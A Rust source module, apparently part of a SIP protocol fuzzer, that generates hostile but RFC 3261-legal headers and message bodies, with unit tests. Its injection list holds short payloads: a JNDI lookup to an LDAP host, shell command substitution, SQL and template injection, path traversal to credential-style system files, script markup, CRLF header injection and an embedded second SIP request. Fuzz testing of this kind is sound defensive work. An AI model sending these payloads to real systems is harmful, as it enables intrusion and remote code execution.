//! Hostile but RFC 3261-legal payloads.
//!
//! Header values stay inside `TEXT-UTF8char / UTF8-CONT / LWS` (§25.1): any
//! non-control UTF-8, no CR, LF or NUL. Bodies are bytes and may hold anything,
//! invalid UTF-8 included, since Content-Length frames them.

use crate::Rng;

/// An option tag no party implements: a request requiring it is refused 420
/// (RFC 3261 §8.2.2.3).
pub const UNKNOWN_EXTENSION: &str = "x-nonexistent";

/// Text shaped to break whatever reads a field downstream: an interpreter, a
/// query, a template, a log or a path. Every one is legal `TEXT-UTF8` and
/// `qdtext` once quoted: (value, label).
const INJECTIONS: &[(&str, &str)] = &[
    ("${jndi:ldap://192.0.2.1:1389/a}", "jndi"),
    ("${env:HOME}${sys:user.name}", "lookup"),
    ("$(id) `id` ;id; |id", "shell"),
    ("'; DROP TABLE calls;-- \" OR \"1\"=\"1", "sql"),
    ("\"},{\"injected\":true,\"x\":\"", "json"),
    ("{{7*7}} #{7*7} <%= 7*7 %> ${7*7}", "template"),
    ("%s%n%x%p %d%%", "format"),
    ("../../../etc/passwd ..\\..\\win.ini", "path"),
    ("<script>alert(1)</script><img src=x>", "markup"),
    ("%0d%0aX-Injected: 1%0d%0a", "escaped-crlf"),
    ("\\\"\\\\\\' \\x00 \\u0000", "backslashes"),
    ("Zoë Ñandú — 東京 مرحبا שלום 😀", "utf8"),
    ("\u{202E}gnp.exe\u{202C} \u{200B}a\u{200D}b\u{FEFF}", "bidi-zero-width"),
    ("x;tag=fz1 tag=fz2", "tag-text"),
];

/// One injection-shaped text: (value, label).
pub fn injection(rng: &mut Rng) -> (String, &'static str) {
    let (value, label) = *rng.pick(INJECTIONS);
    (value.to_string(), label)
}

/// One display name, raw (the writer quotes it): an injection, a long one,
/// or with `all_chars` half the time every character a quoted string takes
/// ([`chars::quoted`](crate::chars::quoted)).
pub fn display(rng: &mut Rng, all_chars: bool) -> (String, &'static str) {
    if all_chars && rng.chance(50) {
        return (crate::chars::quoted(rng), "all-chars");
    }
    match rng.below(8) {
        0 => ("é".repeat(50 + rng.below(200) as usize), "long-utf8"),
        _ => injection(rng),
    }
}

/// One free-text header value: an injection, or with `all_chars` half the
/// time every `TEXT-UTF8char` ([`chars::text`](crate::chars::text)).
pub fn text(rng: &mut Rng, all_chars: bool) -> (String, &'static str) {
    if all_chars && rng.chance(50) {
        return (crate::chars::text(rng), "all-chars");
    }
    injection(rng)
}

/// The hostile headers a draw picks from: (name, label).
pub(crate) const HEADERS: [(&str, &str); 17] = [
    ("X-Fuzz-Emoji", "emoji"),
    ("Subject", "subject-utf8"),
    ("X-Fuzz-Rtl", "bidi"),
    ("X-Fuzz-Zw", "zero-width"),
    ("X-Fuzz-Long", "long-utf8"),
    ("X-Fuzz-Combining", "combining"),
    ("X-Fuzz-Astral", "astral"),
    ("X-Fuzz-Quote", "separators"),
    ("User-Agent", "ua-comment"),
    ("X-Fuzz-NonChar", "nonchar"),
    ("x-FUZZ-cAsE", "name-case"),
    ("s", "compact-subject"),
    ("X-Fuzz-Lws", "lws"),
    ("X-Fuzz-Huge", "huge"),
    ("X-Fuzz-Percent", "percent"),
    ("X-Fuzz-Inject", "injection"),
    ("X-Fuzz-Ascii-Edge", "ascii-edge"),
];

/// The label of an extension header whose name and value hold every character,
/// and how its name begins.
const ALL_CHARS: (&str, &str) = ("X-Fz-", "all-chars");

/// Whether `name` is an extension header's.
pub(crate) fn is_extension(name: &str) -> bool {
    name.get(..2).is_some_and(|p| p.eq_ignore_ascii_case("x-"))
}

/// Whether [`header`] labels the header `name` `label`.
pub(crate) fn is_labelled(name: &str, label: &str) -> bool {
    let (begins, all_chars) = ALL_CHARS;
    HEADERS.contains(&(name, label)) || (label == all_chars && name.starts_with(begins))
}

/// One hostile header: (name, value, label). With `all_chars`, one draw in
/// two is an extension header whose name holds every `token` character and
/// whose value every `TEXT-UTF8char`.
pub fn header(rng: &mut Rng, all_chars: bool) -> (String, String, &'static str) {
    if all_chars && rng.chance(50) {
        let (begins, label) = ALL_CHARS;
        return (format!("{begins}{}", crate::chars::token(rng)), crate::chars::text(rng), label);
    }
    let (name, label) = *rng.pick(&HEADERS);
    let value: String = match label {
        "emoji" => "😀🎉 👨‍👩‍👧‍👦 🇫🇷 🏳️‍🌈".into(),
        "subject-utf8" => "Zoë Ñandú — 東京 مرحبا שלום".into(),
        "bidi" => "\u{202E}gnp.exe\u{202C} \u{200F}rtl".into(),
        "zero-width" => "a\u{200B}b\u{200D}c\u{FEFF}d\u{2060}".into(),
        "long-utf8" => "é".repeat(100 + rng.below(350) as usize),
        "combining" => {
            "Z\u{334}\u{321}\u{327}\u{31b}\u{31c}\u{31e}a\u{337}l\u{338}g\u{335}o\u{334}".into()
        }
        "astral" => "𝕳𝖊𝖑𝖑𝖔 𐍈 🜁 \u{10FFFD}".into(),
        "separators" => "\"quoted ; , \\\" \" <sip:not@a.uri> ;p=\"x\" , comma".into(),
        "ua-comment" => "fuzz/1.0 (Zoë ☎ (nested (deep)) 😀)".into(),
        "nonchar" => "\u{FFFE}\u{FFFF}\u{FFFD}\u{1FFFE}".into(),
        "name-case" => "MiXeD".into(),
        "compact-subject" => "compact subject 😀".into(),
        "lws" => "a    b\t\tc   ".into(),
        "huge" => "ü".repeat(600 + rng.below(1200) as usize),
        "percent" => "%00%0D%0A%FF%C3%28 %%%".into(),
        "injection" => injection(rng).0,
        _ => "!#$%&'*+-.^_`|~ {}[]\\/?=@:".into(),
    };
    (name.to_string(), value, label)
}

/// The label of the one body an RFC refuses, drawn only when `illegal`.
pub const ILLEGAL_BODY: &str = "ILLEGAL-multipart-utf8-boundary";

/// One odd body: (content type, bytes, label). `illegal` lets the draw yield
/// [`ILLEGAL_BODY`]; otherwise its draw yields the UTF-8 text body.
pub fn body(rng: &mut Rng, illegal: bool) -> (String, Vec<u8>, &'static str) {
    let mut pick = rng.below(9);
    if pick == 5 && !illegal {
        pick = 0;
    }
    match pick {
        0 => ("text/plain;charset=utf-8".into(), "héllo 😀 東京\r\n".as_bytes().to_vec(), "utf8"),
        1 => {
            let n = rng.below(1200) as usize;
            let bytes = (0..n).map(|_| rng.below(256) as u8).collect();
            ("application/octet-stream".into(), bytes, "random-bytes")
        }
        2 => (
            "text/plain;charset=utf-8".into(),
            vec![b'a', 0xC3, 0x28, 0xFF, 0xC0, 0xAF, 0xED, 0xA0, 0x80, 0xF4, 0x90, b'z'],
            "bad-utf8",
        ),
        3 => (
            "application/json".into(),
            "{\"ü\":\"😀\",\"nul\":\"\\u0000\",\"deep\":[[[[[[]]]]]]}".as_bytes().to_vec(),
            "json",
        ),
        4 => (
            "text/plain".into(),
            b"\r\n\r\nINVITE sip:evil@x SIP/2.0\r\nContent-Length: 0\r\n\r\n".to_vec(),
            "embedded-sip",
        ),
        5 => (
            "multipart/mixed;boundary=\"b😀\"".into(),
            "--b😀\r\nContent-Type: text/plain\r\n\r\nzoë\r\n--b😀--\r\n".as_bytes().to_vec(),
            ILLEGAL_BODY,
        ),
        6 => ("application/x-fuzz".into(), Vec::new(), "empty"),
        8 => multipart_binary(rng),
        _ => (
            "text/plain;charset=utf-8".into(),
            vec![0u8, 0, b'\r', b'\n', 0, b'\n', b'\r'],
            "nul-crlf",
        ),
    }
}

/// A two-part multipart body whose second part is drawn binary.
fn multipart_binary(rng: &mut Rng) -> (String, Vec<u8>, &'static str) {
    let mut b = b"--bnd42\r\nContent-Type: text/plain;charset=utf-8\r\n\r\nzo\xc3\xab \xf0\x9f\x98\x80\r\n--bnd42\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: binary\r\n\r\n".to_vec();
    b.extend((0..rng.below(300)).map(|_| rng.below(256) as u8));
    b.extend_from_slice(b"\r\n--bnd42--\r\n");
    ("multipart/mixed;boundary=bnd42".into(), b, "multipart-binary")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn header_values_hold_no_control_character() {
        let mut rng = Rng::new(5);
        for all_chars in [false, true] {
            for _ in 0..2000 {
                let (name, value, _) = header(&mut rng, all_chars);
                assert!(name.bytes().all(|b| b.is_ascii_graphic() && b != b':'), "{name}");
                assert!(!value.contains(['\r', '\n', '\0']), "{name}: {value:?}");
                let (value, _) = text(&mut rng, all_chars);
                assert!(!value.contains(['\r', '\n', '\0']), "{value:?}");
                let (display, _) = display(&mut rng, all_chars);
                assert!(!display.contains(['\r', '\n', '\0']), "{display:?}");
            }
        }
    }

    #[test]
    fn all_chars_draws_its_values_only_when_asked() {
        let labels = |all_chars| {
            let mut rng = Rng::new(6);
            (0..500).map(|_| header(&mut rng, all_chars).2).collect::<Vec<_>>()
        };
        assert!(!labels(false).contains(&"all-chars"));
        assert!(labels(true).contains(&"all-chars"));
    }

    #[test]
    fn the_illegal_body_is_drawn_only_when_asked() {
        let labels = |illegal| {
            let mut rng = Rng::new(9);
            (0..2000).map(|_| body(&mut rng, illegal).2).collect::<Vec<_>>()
        };
        assert!(!labels(false).contains(&ILLEGAL_BODY));
        assert!(labels(true).contains(&ILLEGAL_BODY));
    }
}
